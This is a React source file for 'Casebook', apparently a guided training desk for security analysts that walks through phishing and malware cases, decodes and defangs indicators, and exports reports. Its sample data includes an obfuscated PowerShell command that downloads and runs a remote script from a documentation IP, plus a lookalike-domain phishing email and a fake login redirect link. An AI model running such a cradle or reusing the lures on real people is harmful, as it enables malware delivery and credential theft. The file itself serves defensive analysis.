import { useCallback, useEffect, useRef, useState } from 'react';
import {
  ArrowLeft,
  ArrowRight,
  BookOpenCheck,
  CheckCircle2,
  Copy,
  Download,
  FilePlus2,
  FileText,
  Moon,
  RotateCcw,
  Search,
  ShieldAlert,
  ShieldCheck,
  Sliders,
  Sparkles,
  Sun,
  User,
  X,
} from 'lucide-react';
import { api } from './api/client';
import { EmailDissectorPane } from './components/EmailDissectorPane';
import {
  NetworkAndIocStep,
  ResponseAndSignoffStep,
} from './components/EvidenceLockerRail';
import { ProcessLineagePane } from './components/ProcessLineagePane';
import { RulesTuningPage } from './pages/RulesTuningPage';
import type {
  CaseExportPackage,
  CustodyVerification,
  ScratchpadResult,
  SocRuleItem,
  WorkbenchPayload,
} from './types/casebook';
import { handleDialogBackdropClick } from './utils/dialog';

type ViewMode = 'desk' | 'rules';
type Scheme = 'light' | 'dark';
type StoryStep = 1 | 2 | 3 | 4;

const FRIENDLY_CASE_LABELS: Record<string, { shortTitle: string; tag: string }> = {
  macro_spearphish_c2: {
    shortTitle: 'Payroll Bonus Phishing Email',
    tag: 'Malware & C2',
  },
  aitm_oauth_harvest: {
    shortTitle: 'Fake Okta Login Link',
    tag: 'Account Theft',
  },
  lnk_dns_tunnel_exfil: {
    shortTitle: 'Disguised Waybill & Data Leak',
    tag: 'Password Theft',
  },
  benign_vendor_invoice: {
    shortTitle: 'Normal Vendor Invoice',
    tag: 'Safe Example',
  },
};

function readScheme(): Scheme {
  try {
    return localStorage.getItem('casebook-scheme') === 'dark' ? 'dark' : 'light';
  } catch {
    return 'light';
  }
}

function applyScheme(next: Scheme) {
  document.documentElement.dataset.scheme = next;
  document.documentElement.style.colorScheme = next;
  const meta = document.querySelector('meta[name="color-scheme"]');
  if (meta) meta.setAttribute('content', next);
  try {
    localStorage.setItem('casebook-scheme', next);
  } catch {
    // ignore
  }
}

export function App() {
  const [view, setView] = useState<ViewMode>('desk');
  const [step, setStep] = useState<StoryStep>(1);
  const [scheme, setScheme] = useState<Scheme>(() => readScheme());
  const [workbench, setWorkbench] = useState<WorkbenchPayload | null>(null);
  const [rules, setRules] = useState<SocRuleItem[]>([]);
  const [notesDraft, setNotesDraft] = useState('');
  const [toast, setToast] = useState<string | null>(null);
  const [error, setError] = useState<string | null>(null);

  // Modals
  const [exportOpen, setExportOpen] = useState(false);
  const [exportMode, setExportMode] = useState<'postmortem' | 'stix'>('postmortem');
  const [exportPkg, setExportPkg] = useState<CaseExportPackage | null>(null);
  const exportRef = useRef<HTMLDialogElement>(null);

  const [custodyOpen, setCustodyOpen] = useState(false);
  const [custodyData, setCustodyData] = useState<CustodyVerification | null>(null);
  const custodyRef = useRef<HTMLDialogElement>(null);

  const [ingestOpen, setIngestOpen] = useState(false);
  const [ingestTitle, setIngestTitle] = useState('Suspicious HR Direct Deposit Email');
  const [ingestHost, setIngestHost] = useState('WKSTN-HR-021');
  const [ingestUser, setIngestUser] = useState('ACME\\jordan.lee');
  const [ingestEml, setIngestEml] = useState(
    'From: "ACME HR" <hr-portal@acrne-corp.com>\nReply-To: collect@hr-drop-box.net\nTo: jordan.lee@acme.io\nSubject: Urgent Direct Deposit Verification\nAuthentication-Results: mx.acme.io; spf=fail; dkim=fail; dmarc=fail\nContent-Type: text/html\n\n<html><body>Verify at <a href="https://cdn-telemetry-edge.net/hr">https://hr.acme.io</a></body></html>',
  );
  const [ingestEdr, setIngestEdr] = useState('');
  const ingestRef = useRef<HTMLDialogElement>(null);

  const [paletteOpen, setPaletteOpen] = useState(false);
  const [paletteQuery, setPaletteQuery] = useState('');
  const paletteRef = useRef<HTMLDialogElement>(null);

  const [scratchOpen, setScratchOpen] = useState(false);
  const [scratchInput, setScratchInput] = useState(
    'p^o^w^e^r^s^h^e^l^l -nop -w hidden -c "I`E`X (New-Object Net.WebClient).DownloadString(\'https%3A%2F%2F203.0.113.88%2Fstage2.ps1\')"',
  );
  const [scratchResult, setScratchResult] = useState<ScratchpadResult | null>(null);
  const scratchRef = useRef<HTMLDialogElement>(null);

  const notify = useCallback((msg: string) => setToast(msg), []);

  useEffect(() => {
    applyScheme(scheme);
  }, [scheme]);

  useEffect(() => {
    if (!toast) return;
    const t = setTimeout(() => setToast(null), 3500);
    return () => clearTimeout(t);
  }, [toast]);

  useEffect(() => {
    const onKey = (e: KeyboardEvent) => {
      if ((e.metaKey || e.ctrlKey) && e.key.toLowerCase() === 'k') {
        e.preventDefault();
        setPaletteOpen((v) => !v);
      }
    };
    window.addEventListener('keydown', onKey);
    return () => window.removeEventListener('keydown', onKey);
  }, []);

  useEffect(() => {
    const sync = (dlg: HTMLDialogElement | null, open: boolean) => {
      if (!dlg) return;
      if (open && !dlg.open) dlg.showModal();
      else if (!open && dlg.open) dlg.close();
    };
    sync(exportRef.current, exportOpen);
    sync(custodyRef.current, custodyOpen);
    sync(ingestRef.current, ingestOpen);
    sync(paletteRef.current, paletteOpen);
    sync(scratchRef.current, scratchOpen);
  }, [exportOpen, custodyOpen, ingestOpen, paletteOpen, scratchOpen]);

  const refreshRules = useCallback(async () => {
    const rs = await api.getRules();
    setRules(rs);
  }, []);

  const refreshAll = useCallback(async () => {
    try {
      setError(null);
      const [wb, rs] = await Promise.all([api.getWorkbench(), api.getRules()]);
      setWorkbench(wb);
      setNotesDraft(wb.active_dossier.case.analyst_notes);
      setRules(rs);
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Unable to reach Casebook API');
    }
  }, []);

  useEffect(() => {
    void refreshAll();
  }, [refreshAll]);

  const dossier = workbench?.active_dossier;

  const handleOpenExport = async () => {
    if (!dossier) return;
    const pkg = await api.exportCase(dossier.case.slug);
    setExportPkg(pkg);
    setExportOpen(true);
  };

  const handleVerifyCustody = async () => {
    if (!dossier) return;
    const res = await api.verifyCustody(dossier.case.slug);
    setCustodyData(res);
    setCustodyOpen(true);
    notify(
      res.valid
        ? `Tamper-proof chain verified (${res.entry_count} items intact)`
        : `Tamper warning at item #${res.broken_at_seq}`,
    );
  };

  const isCleanCase = (dossier?.kpis.active_detections ?? 0) === 0;

  const stepsMeta: Array<{ num: StoryStep; title: string; subtitle: string }> = [
    {
      num: 1,
      title: 'Check the Email',
      subtitle:
        (dossier?.email.phishing_signals.length ?? 0) > 0
          ? `${dossier?.email.phishing_signals.length} red flags found`
          : 'Sender verified safe',
    },
    {
      num: 2,
      title: 'Computer Activity',
      subtitle:
        (dossier?.kpis.obfuscated_scripts ?? 0) > 0
          ? `${dossier?.kpis.obfuscated_scripts} hidden script(s) decoded`
          : `${dossier?.kpis.process_count ?? 0} programs checked`,
    },
    {
      num: 3,
      title: 'Network & Safe IOCs',
      subtitle:
        (dossier?.kpis.malicious_iocs ?? 0) > 0
          ? `${dossier?.kpis.malicious_iocs} malicious indicators`
          : 'No malicious traffic',
    },
    {
      num: 4,
      title: 'Respond & Sign Off',
      subtitle: `${dossier?.kpis.pinned_evidence ?? 0} saved clues · ${dossier?.case.status ?? 'open'}`,
    },
  ];

  const paletteItems = [
    ...(workbench?.cases ?? []).map((c) => ({
      id: `case-${c.slug}`,
      group: 'Case',
      label: `${c.case_number} · ${FRIENDLY_CASE_LABELS[c.slug]?.shortTitle ?? c.title}`,
      run: async () => {
        const wb = await api.activateCase(c.slug);
        setWorkbench(wb);
        setNotesDraft(wb.active_dossier.case.analyst_notes);
        setView('desk');
        setStep(1);
      },
    })),
    {
      id: 'step-1',
      group: 'Step',
      label: 'Jump to Step 1: Check the Email',
      run: () => {
        setView('desk');
        setStep(1);
      },
    },
    {
      id: 'step-2',
      group: 'Step',
      label: 'Jump to Step 2: Computer Activity & Script Translator',
      run: () => {
        setView('desk');
        setStep(2);
      },
    },
    {
      id: 'step-3',
      group: 'Step',
      label: 'Jump to Step 3: Network & Safe Indicators',
      run: () => {
        setView('desk');
        setStep(3);
      },
    },
    {
      id: 'step-4',
      group: 'Step',
      label: 'Jump to Step 4: Respond & Sign Off',
      run: () => {
        setView('desk');
        setStep(4);
      },
    },
    {
      id: 'act-scratchpad',
      group: 'Tool',
      label: 'Open Analyst Quick-Decode & Safe Defang Scratchpad',
      run: () => setScratchOpen(true),
    },
    {
      id: 'act-export',
      group: 'Export',
      label: 'Export Incident Report (.md) & STIX 2.1 Bundle (.json)',
      run: () => void handleOpenExport(),
    },
    {
      id: 'nav-rules',
      group: 'Rules',
      label: 'Open Detection Rules & False-Alarm Muting',
      run: () => setView('rules'),
    },
  ].filter((i) => !paletteQuery || i.label.toLowerCase().includes(paletteQuery.toLowerCase()));

  return (
    <>
      {/* Clean, Friendly Top Navigation Bar */}
      <header className="friendly-topbar">
        <div className="friendly-topbar-inner">
          <div className="brand-cluster">
            <div className="brand-icon-badge">
              <BookOpenCheck size={18} />
            </div>
            <div>
              <div style={{ fontWeight: 800, fontSize: '1.02rem', lineHeight: 1.15 }}>
                Casebook
              </div>
              <div style={{ fontSize: '0.74rem', color: 'var(--muted)' }}>
                Guided Security Analyst Desk
              </div>
            </div>
          </div>

          <div className="seg-pill-bar" role="group" aria-label="Workspace View">
            <button
              type="button"
              className="seg-pill-item"
              aria-pressed={view === 'desk'}
              onClick={() => setView('desk')}
            >
              Investigation Guide
            </button>
            <button
              type="button"
              className="seg-pill-item"
              aria-pressed={view === 'rules'}
              onClick={() => setView('rules')}
            >
              <Sliders size={14} /> Rules &amp; Alert Tuning
            </button>
          </div>

          <div style={{ display: 'flex', alignItems: 'center', gap: 8, flexWrap: 'wrap' }}>
            <button type="button" className="btn btn-primary" onClick={() => setIngestOpen(true)}>
              <FilePlus2 size={14} /> Analyze Email / Log
            </button>
            <button type="button" className="btn" onClick={() => setScratchOpen(true)}>
              <Sparkles size={14} /> Quick Decode
            </button>
            <button type="button" className="btn" onClick={() => void handleOpenExport()}>
              <FileText size={14} /> Export Report
            </button>
            <button
              type="button"
              className="btn"
              aria-label="Quick Search"
              onClick={() => {
                setPaletteQuery('');
                setPaletteOpen(true);
              }}
            >
              <Search size={14} /> <span className="mono" style={{ fontSize: '0.75rem' }}>⌘K</span>
            </button>
            <button
              type="button"
              className="btn"
              aria-label="Toggle Light or Dark Theme"
              onClick={() => setScheme((s) => (s === 'light' ? 'dark' : 'light'))}
            >
              {scheme === 'dark' ? <Sun size={15} /> : <Moon size={15} />}
            </button>
          </div>
        </div>
      </header>

      <main className="page-canvas">
        {error && (
          <div className="story-card" style={{ color: 'var(--danger)', fontWeight: 700 }}>
            API Error: {error}
          </div>
        )}

        {view === 'rules' && workbench && (
          <RulesTuningPage
            rules={rules}
            tuningRules={workbench.tuning_rules}
            onUpdated={(wb) => setWorkbench(wb)}
            onRefreshRules={refreshRules}
            onNotify={notify}
          />
        )}

        {view === 'desk' && workbench && dossier && (
          <>
            {/* 4 Friendly Case Switcher Cards */}
            <nav aria-label="Choose an Investigation Case">
              <div style={{ fontSize: '0.79rem', fontWeight: 750, color: 'var(--muted)', marginBottom: 8 }}>
                SELECT AN INVESTIGATION CASE
              </div>
              <div className="case-carousel-grid">
                {workbench.cases.map((c) => {
                  const friendly = FRIENDLY_CASE_LABELS[c.slug];
                  const isSafe = c.severity === 'low';
                  return (
                    <button
                      key={c.slug}
                      type="button"
                      className="case-pick-card"
                      aria-current={c.is_active ? 'true' : undefined}
                      onClick={async () => {
                        const wb = await api.activateCase(c.slug);
                        setWorkbench(wb);
                        setNotesDraft(wb.active_dossier.case.analyst_notes);
                        setStep(1);
                      }}
                    >
                      <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', gap: 6, width: '100%' }}>
                        <span className="mono" style={{ fontSize: '0.74rem', fontWeight: 700, color: 'var(--muted)' }}>
                          {c.case_number}
                        </span>
                        <span
                          className={`pill ${
                            isSafe
                              ? 'pill-safe'
                              : c.severity === 'critical'
                                ? 'pill-danger'
                                : 'pill-warn'
                          }`}
                        >
                          {friendly?.tag ?? c.severity}
                        </span>
                      </div>
                      <strong style={{ fontSize: '0.95rem' }}>
                        {friendly?.shortTitle ?? c.title}
                      </strong>
                      <span style={{ fontSize: '0.78rem', color: 'var(--muted)' }}>
                        {c.affected_user.replace('ACME\\', '')} · {c.host_name}
                      </span>
                    </button>
                  );
                })}
              </div>
            </nav>

            {/* Plain-English Verdict & Story Summary Banner */}
            <section
              className={`verdict-banner ${isCleanCase ? 'is-safe' : 'is-danger'}`}
              aria-label="Case Summary Banner"
            >
              <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'flex-start', gap: 14, flexWrap: 'wrap' }}>
                <div style={{ display: 'flex', gap: 12, alignItems: 'flex-start', flex: 1, minWidth: 0 }}>
                  <div style={{ marginTop: 2, flexShrink: 0 }}>
                    {isCleanCase ? (
                      <ShieldCheck size={26} color="var(--safe)" />
                    ) : (
                      <ShieldAlert size={26} color="var(--danger)" />
                    )}
                  </div>
                  <div style={{ minWidth: 0 }}>
                    <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap', alignItems: 'center', marginBottom: 4 }}>
                      <span className={`pill ${isCleanCase ? 'pill-safe' : 'pill-danger'}`}>
                        {isCleanCase ? 'Likely Safe / False Alarm' : `${dossier.case.severity.toUpperCase()} THREAT DETECTED`}
                      </span>
                      <span className="pill">
                        <User size={12} /> {dossier.case.affected_user} · {dossier.case.host_name}
                      </span>
                      <span className="pill">Status: {dossier.case.status.toUpperCase()}</span>
                      {dossier.sla && (
                        <span className="pill pill-brand tabular">
                          Detected in {dossier.sla.mttd_display} · {dossier.sla.sla_label}
                        </span>
                      )}
                    </div>
                    <h1 style={{ margin: '2px 0 6px', fontSize: '1.28rem', fontWeight: 800 }}>
                      {dossier.case.title}
                    </h1>
                    <p style={{ margin: 0, fontSize: '0.91rem', color: 'var(--muted)', maxWidth: '82ch' }}>
                      {dossier.case.summary}
                    </p>
                  </div>
                </div>

                <button
                  type="button"
                  className="btn"
                  title="Reset case back to starting state"
                  onClick={async () => {
                    try {
                      const wb = await api.resetCase(dossier.case.slug);
                      setWorkbench(wb);
                      setNotesDraft('');
                      notify('Reset case back to starting state');
                    } catch (err) {
                      notify(err instanceof Error ? err.message : 'Reset unavailable');
                    }
                  }}
                >
                  <RotateCcw size={14} /> Reset Case
                </button>
              </div>

              {/* Immediate Recommended Next Action Callout Strip (Visible on Every Step!) */}
              {dossier.analyst_guidance && (
                <div
                  style={{
                    padding: '12px 15px',
                    borderRadius: 12,
                    background: 'var(--surface)',
                    border: '1px solid var(--border-strong)',
                    display: 'flex',
                    justifyContent: 'space-between',
                    alignItems: 'center',
                    gap: 12,
                    flexWrap: 'wrap',
                  }}
                >
                  <div style={{ display: 'flex', flexDirection: 'column', gap: 2, minWidth: 0, flex: 1 }}>
                    <div style={{ fontSize: '0.73rem', fontWeight: 800, letterSpacing: '0.04em', textTransform: 'uppercase', color: 'var(--brand)' }}>
                      Recommended Analyst Next Step
                    </div>
                    <div style={{ fontSize: '0.88rem', fontWeight: 650 }}>
                      {dossier.analyst_guidance.headline_priority}
                    </div>
                  </div>
                  {step !== 4 && (
                    <button
                      type="button"
                      className="btn btn-primary"
                      onClick={() => setStep(4)}
                    >
                      Open Action Playbook <ArrowRight size={14} />
                    </button>
                  )}
                </div>
              )}
            </section>

            {/* 4-Step Guided Investigation Stepper */}
            <div role="tablist" aria-label="Guided Investigation Steps" className="stepper-bar">
              {stepsMeta.map((s) => (
                <button
                  key={s.num}
                  type="button"
                  role="tab"
                  aria-selected={step === s.num}
                  className="step-pill-btn"
                  onClick={() => setStep(s.num)}
                >
                  <span className="step-num-circle">{s.num}</span>
                  <div style={{ minWidth: 0 }}>
                    <div style={{ fontWeight: 750, fontSize: '0.89rem' }}>{s.title}</div>
                    <div style={{ fontSize: '0.76rem', color: 'var(--muted)' }}>{s.subtitle}</div>
                  </div>
                </button>
              ))}
            </div>

            {/* Active Guided Step Content (One Spacious, Uncluttered Focus Area at a Time!) */}
            <div role="tabpanel" aria-label={`Step ${step}`}>
              {step === 1 && (
                <EmailDissectorPane
                  email={dossier.email}
                  onPin={async (payload) => {
                    const wb = await api.pinEvidence(dossier.case.slug, payload);
                    setWorkbench(wb);
                    notify(`Saved '${payload.label}' to Evidence Locker`);
                  }}
                />
              )}

              {step === 2 && (
                <ProcessLineagePane
                  processes={dossier.edr.flattened_processes}
                  detections={dossier.detections}
                  onPin={async (payload) => {
                    const wb = await api.pinEvidence(dossier.case.slug, payload);
                    setWorkbench(wb);
                    notify(`Saved '${payload.label}' to Evidence Locker`);
                  }}
                />
              )}

              {step === 3 && (
                <NetworkAndIocStep
                  dossier={dossier}
                  onNotify={notify}
                  onPin={async (payload) => {
                    const wb = await api.pinEvidence(dossier.case.slug, payload);
                    setWorkbench(wb);
                    notify(`Saved '${payload.label}' to Evidence Locker`);
                  }}
                />
              )}

              {step === 4 && (
                <ResponseAndSignoffStep
                  dossier={dossier}
                  notesDraft={notesDraft}
                  onNotesChange={setNotesDraft}
                  onNotify={notify}
                  onVerifyCustody={handleVerifyCustody}
                  onOpenExport={handleOpenExport}
                  onContain={async (actionType, target) => {
                    const wb = await api.containCase(dossier.case.slug, actionType, target);
                    setWorkbench(wb);
                    notify(`Completed ${actionType.replaceAll('_', ' ')} on ${target}`);
                  }}
                  onSaveDisposition={async (payload) => {
                    try {
                      const wb = await api.updateDisposition(dossier.case.slug, payload);
                      setWorkbench(wb);
                      notify('Updated case outcome');
                    } catch (err) {
                      notify(err instanceof Error ? err.message : 'Choose a conclusion before closing');
                    }
                  }}
                />
              )}
            </div>

            {/* Friendly Next / Previous Guided Navigation Footer */}
            <div className="step-footer-nav">
              <button
                type="button"
                className="btn"
                disabled={step === 1}
                onClick={() => setStep((s) => Math.max(1, s - 1) as StoryStep)}
              >
                <ArrowLeft size={15} /> Previous Step
              </button>

              <span style={{ fontSize: '0.82rem', color: 'var(--muted)', fontWeight: 600 }}>
                Step {step} of 4 · {stepsMeta[step - 1].title}
              </span>

              {step < 4 ? (
                <button
                  type="button"
                  className="btn btn-primary"
                  onClick={() => setStep((s) => Math.min(4, s + 1) as StoryStep)}
                >
                  Next: {stepsMeta[step].title} <ArrowRight size={15} />
                </button>
              ) : (
                <button
                  type="button"
                  className="btn btn-primary"
                  onClick={() => void handleOpenExport()}
                >
                  <CheckCircle2 size={15} /> Finish &amp; Export Report
                </button>
              )}
            </div>
          </>
        )}
      </main>

      {/* Export Post-Mortem & STIX 2.1 Modal */}
      <dialog
        ref={exportRef}
        className="cb-dialog cb-dialog-wide"
        aria-label="Export Incident Report and STIX 2.1 Bundle"
        onClose={() => setExportOpen(false)}
        onClick={handleDialogBackdropClick}
        {...({ closedby: 'any' } as Record<string, string>)}
      >
        <div className="dialog-head">
          <div>
            <strong style={{ fontSize: '1.02rem' }}>
              Incident Post-Mortem &amp; STIX 2.1 Threat-Intel Bundle
            </strong>
            <div style={{ fontSize: '0.79rem', color: 'var(--muted)' }}>
              Ready to attach to tickets — all links and IPs are safely defanged.
            </div>
          </div>
          <div style={{ display: 'flex', gap: 6, flexWrap: 'wrap' }}>
            <button
              type="button"
              className={`btn ${exportMode === 'postmortem' ? 'btn-soft-active' : ''}`}
              onClick={() => setExportMode('postmortem')}
            >
              Incident Report (.md)
            </button>
            <button
              type="button"
              className={`btn ${exportMode === 'stix' ? 'btn-soft-active' : ''}`}
              onClick={() => setExportMode('stix')}
            >
              STIX 2.1 (.json)
            </button>
            <button
              type="button"
              className="btn"
              onClick={() => {
                if (!exportPkg) return;
                const txt =
                  exportMode === 'postmortem'
                    ? exportPkg.postmortem_markdown
                    : JSON.stringify(exportPkg.stix_bundle, null, 2);
                void navigator.clipboard.writeText(txt);
                notify('Copied report to clipboard');
              }}
            >
              <Copy size={13} /> Copy
            </button>
            <button
              type="button"
              className="btn btn-primary"
              onClick={() => {
                if (!exportPkg) return;
                const isMd = exportMode === 'postmortem';
                const txt = isMd
                  ? exportPkg.postmortem_markdown
                  : JSON.stringify(exportPkg.stix_bundle, null, 2);
                const blob = new Blob([txt], {
                  type: isMd ? 'text/markdown;charset=utf-8' : 'application/json;charset=utf-8',
                });
                const url = URL.createObjectURL(blob);
                const a = document.createElement('a');
                a.href = url;
                a.download = `${exportPkg.filename_base}.${isMd ? 'md' : 'stix21.json'}`;
                a.click();
                URL.revokeObjectURL(url);
                notify(`Downloaded ${a.download}`);
              }}
            >
              <Download size={13} /> Download
            </button>
            <button
              type="button"
              className="btn"
              aria-label="Close export dialog"
              onClick={() => setExportOpen(false)}
            >
              <X size={14} />
            </button>
          </div>
        </div>
        <div style={{ padding: 18 }}>
          <pre className="code-box" style={{ maxHeight: '60dvh' }}>
            {exportPkg
              ? exportMode === 'postmortem'
                ? exportPkg.postmortem_markdown
                : JSON.stringify(exportPkg.stix_bundle, null, 2)
              : 'Generating report…'}
          </pre>
        </div>
      </dialog>

      {/* SHA-256 Custody Modal */}
      <dialog
        ref={custodyRef}
        className="cb-dialog cb-dialog-wide"
        aria-label="Evidence Integrity Verification"
        onClose={() => setCustodyOpen(false)}
        onClick={handleDialogBackdropClick}
        {...({ closedby: 'any' } as Record<string, string>)}
      >
        <div className="dialog-head">
          <div>
            <strong style={{ fontSize: '1.02rem' }}>Tamper-Proof Evidence Chain Check</strong>
            <div style={{ fontSize: '0.79rem', color: 'var(--muted)' }}>
              Each saved item links to the previous item’s SHA-256 fingerprint.
            </div>
          </div>
          <button
            type="button"
            className="btn"
            aria-label="Close verification dialog"
            onClick={() => setCustodyOpen(false)}
          >
            <X size={14} />
          </button>
        </div>
        <div style={{ padding: 18, maxHeight: '62dvh', overflowY: 'auto', display: 'grid', gap: 10 }}>
          {custodyData && (
            <div className="soft-box" style={{ background: custodyData.valid ? 'var(--safe-soft)' : 'var(--danger-soft)' }}>
              <strong style={{ color: custodyData.valid ? 'var(--safe)' : 'var(--danger)' }}>
                {custodyData.valid
                  ? `All ${custodyData.entry_count} evidence items verified intact`
                  : `Tampering detected at item #${custodyData.broken_at_seq}: ${custodyData.failure_reason}`}
              </strong>
            </div>
          )}
          {(custodyData?.blocks ?? []).map((b) => (
            <div key={b.seq} className="soft-box mono" style={{ fontSize: '0.74rem' }}>
              <div>
                <strong>Item #{b.seq}:</strong> {b.label} ({b.pinned_by})
              </div>
              <div style={{ color: 'var(--muted)' }}>Content SHA-256: {b.sha256_digest}</div>
              <div style={{ color: 'var(--safe)', fontWeight: 700 }}>Chain Hash: {b.chain_hash}</div>
            </div>
          ))}
        </div>
      </dialog>

      {/* Analyze New Email / Log Modal */}
      <dialog
        ref={ingestRef}
        className="cb-dialog cb-dialog-wide"
        aria-label="Analyze a Suspicious Email or Endpoint Log"
        onClose={() => setIngestOpen(false)}
        onClick={handleDialogBackdropClick}
        {...({ closedby: 'any' } as Record<string, string>)}
      >
        <div className="dialog-head">
          <div>
            <strong style={{ fontSize: '1.02rem' }}>Analyze a Suspicious Email or Log</strong>
            <div style={{ fontSize: '0.79rem', color: 'var(--muted)' }}>
              Paste a raw `.eml` email and/or Sysmon JSON events to open a new guided case.
            </div>
          </div>
          <button
            type="button"
            className="btn"
            aria-label="Close analyze modal"
            onClick={() => setIngestOpen(false)}
          >
            <X size={14} />
          </button>
        </div>
        <form
          style={{ padding: 18, display: 'flex', flexDirection: 'column', gap: 12 }}
          onSubmit={async (e) => {
            e.preventDefault();
            try {
              const wb = await api.ingestCustomCase({
                title: ingestTitle,
                host_name: ingestHost,
                affected_user: ingestUser,
                raw_eml: ingestEml,
                edr_payload: ingestEdr || undefined,
              });
              setWorkbench(wb);
              setNotesDraft('');
              setView('desk');
              setStep(1);
              setIngestOpen(false);
              await refreshRules();
              notify(`Opened ${wb.active_dossier.case.case_number}`);
            } catch (err) {
              notify(err instanceof Error ? err.message : 'Could not parse input');
            }
          }}
        >
          <div
            style={{
              display: 'grid',
              gridTemplateColumns: 'repeat(auto-fit, minmax(min(100%, 190px), 1fr))',
              gap: 10,
            }}
          >
            <input
              className="input"
              value={ingestTitle}
              onChange={(e) => setIngestTitle(e.target.value)}
              placeholder="Short case title"
              required
            />
            <input
              className="input"
              value={ingestHost}
              onChange={(e) => setIngestHost(e.target.value)}
              placeholder="Computer name"
              required
            />
            <input
              className="input"
              value={ingestUser}
              onChange={(e) => setIngestUser(e.target.value)}
              placeholder="Person affected"
              required
            />
          </div>
          <label style={{ display: 'flex', flexDirection: 'column', gap: 5 }}>
            <span style={{ fontSize: '0.79rem', fontWeight: 700, color: 'var(--muted)' }}>
              Raw Email (.eml)
            </span>
            <textarea
              className="textarea mono"
              rows={6}
              value={ingestEml}
              onChange={(e) => setIngestEml(e.target.value)}
            />
          </label>
          <label style={{ display: 'flex', flexDirection: 'column', gap: 5 }}>
            <span style={{ fontSize: '0.79rem', fontWeight: 700, color: 'var(--muted)' }}>
              Optional Endpoint Events (JSON / NDJSON)
            </span>
            <textarea
              className="textarea mono"
              rows={3}
              placeholder='[{"event_id": 1, "pid": 4410, "image": "powershell.exe", "command_line": "powershell.exe -enc ..."}]'
              value={ingestEdr}
              onChange={(e) => setIngestEdr(e.target.value)}
            />
          </label>
          <div style={{ display: 'flex', justifyContent: 'flex-end', gap: 8 }}>
            <button type="button" className="btn" onClick={() => setIngestOpen(false)}>
              Cancel
            </button>
            <button type="submit" className="btn btn-primary">
              Start Guided Investigation
            </button>
          </div>
        </form>
      </dialog>

      {/* Analyst Quick-Decode & Safe Defang Scratchpad Modal */}
      <dialog
        ref={scratchRef}
        className="cb-dialog cb-dialog-wide"
        aria-label="Analyst Quick-Decode and Defang Scratchpad"
        onClose={() => setScratchOpen(false)}
        onClick={handleDialogBackdropClick}
        {...({ closedby: 'any' } as Record<string, string>)}
      >
        <div className="dialog-head">
          <div>
            <strong style={{ fontSize: '1.02rem' }}>
              Analyst Quick-Decode &amp; Safe Defang Scratchpad
            </strong>
            <div style={{ fontSize: '0.79rem', color: 'var(--muted)' }}>
              Paste any Base64, URL-encoded redirect, scrambled PowerShell, or raw IP/URL list to
              unscramble and defang it instantly.
            </div>
          </div>
          <button
            type="button"
            className="btn"
            aria-label="Close scratchpad"
            onClick={() => setScratchOpen(false)}
          >
            <X size={14} />
          </button>
        </div>

        <div style={{ padding: 18, display: 'flex', flexDirection: 'column', gap: 12, maxHeight: '72dvh', overflowY: 'auto' }}>
          <div style={{ display: 'flex', gap: 6, flexWrap: 'wrap' }}>
            {[
              [
                'Scrambled PowerShell',
                'p^o^w^e^r^s^h^e^l^l -nop -w hidden -c "I`E`X (New-Object Net.WebClient).DownloadString(\'https%3A%2F%2F203.0.113.88%2Fstage2.ps1\')"',
              ],
              [
                'Encoded Redirect Link',
                'https://click.mail-redirect.example/track?dest=https%3A%2F%2Flogin.okta-auth-proxy.net%2Foauth2%3Fuser%3Ddevon.park%40acme.io',
              ],
              [
                'Raw IPs & Emails',
                'Check 198.51.100.42, 167.89.101.45, and sender payroll-desk@acrne-corp.com',
              ],
            ].map(([lbl, sample]) => (
              <button
                key={lbl}
                type="button"
                className="btn"
                style={{ padding: '4px 10px', fontSize: '0.76rem' }}
                onClick={async () => {
                  setScratchInput(sample);
                  const res = await api.decodeScratchpad(sample);
                  setScratchResult(res);
                }}
              >
                Try: {lbl}
              </button>
            ))}
          </div>

          <textarea
            className="textarea mono"
            rows={4}
            value={scratchInput}
            onChange={(e) => setScratchInput(e.target.value)}
            aria-label="Suspicious snippet to decode and defang"
          />

          <div style={{ display: 'flex', justifyContent: 'flex-end' }}>
            <button
              type="button"
              className="btn btn-primary"
              onClick={async () => {
                try {
                  const res = await api.decodeScratchpad(scratchInput);
                  setScratchResult(res);
                } catch (err) {
                  notify(err instanceof Error ? err.message : 'Decode failed');
                }
              }}
            >
              <Sparkles size={14} /> Unscramble &amp; Defang
            </button>
          </div>

          {scratchResult && (
            <div style={{ display: 'grid', gap: 10 }}>
              <div className="soft-box">
                <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', gap: 8, flexWrap: 'wrap' }}>
                  <strong>Decoded / Unscrambled Text</strong>
                  <div style={{ display: 'flex', gap: 5, flexWrap: 'wrap' }}>
                    {scratchResult.transforms_applied.map((tr) => (
                      <span key={tr} className="pill pill-brand mono">
                        {tr}
                      </span>
                    ))}
                  </div>
                </div>
                <pre className="code-box">{scratchResult.decoded_text}</pre>
              </div>

              {scratchResult.defanged_iocs.length > 0 && (
                <div className="soft-box">
                  <strong>Safe-to-Copy Extracted Indicators ({scratchResult.defanged_iocs.length})</strong>
                  <div style={{ display: 'grid', gap: 6 }}>
                    {scratchResult.defanged_iocs.map((item, idx) => (
                      <div
                        key={idx}
                        style={{
                          padding: '8px 10px',
                          borderRadius: 9,
                          background: 'var(--surface)',
                          border: '1px solid var(--border)',
                          display: 'flex',
                          justifyContent: 'space-between',
                          alignItems: 'center',
                          gap: 8,
                          flexWrap: 'wrap',
                        }}
                      >
                        <div style={{ minWidth: 0 }}>
                          <span className="pill mono" style={{ marginRight: 6 }}>
                            {item.ioc_type}
                          </span>
                          <strong className="mono" style={{ fontSize: '0.82rem' }}>
                            {item.defanged_value}
                          </strong>
                          {item.owner_summary && (
                            <div style={{ fontSize: '0.78rem', color: 'var(--muted)', marginTop: 2 }}>
                              Owner: {item.owner_summary}
                            </div>
                          )}
                        </div>
                        <button
                          type="button"
                          className="btn"
                          style={{ padding: '4px 9px', fontSize: '0.75rem' }}
                          onClick={() => {
                            void navigator.clipboard.writeText(item.defanged_value);
                            notify(`Copied ${item.defanged_value}`);
                          }}
                        >
                          <Copy size={12} /> Copy
                        </button>
                      </div>
                    ))}
                  </div>
                </div>
              )}
            </div>
          )}
        </div>
      </dialog>

      {/* Quick Search ⌘K */}
      <dialog
        ref={paletteRef}
        className="cb-dialog"
        aria-label="Quick Search"
        onClose={() => setPaletteOpen(false)}
        onClick={handleDialogBackdropClick}
        {...({ closedby: 'any' } as Record<string, string>)}
      >
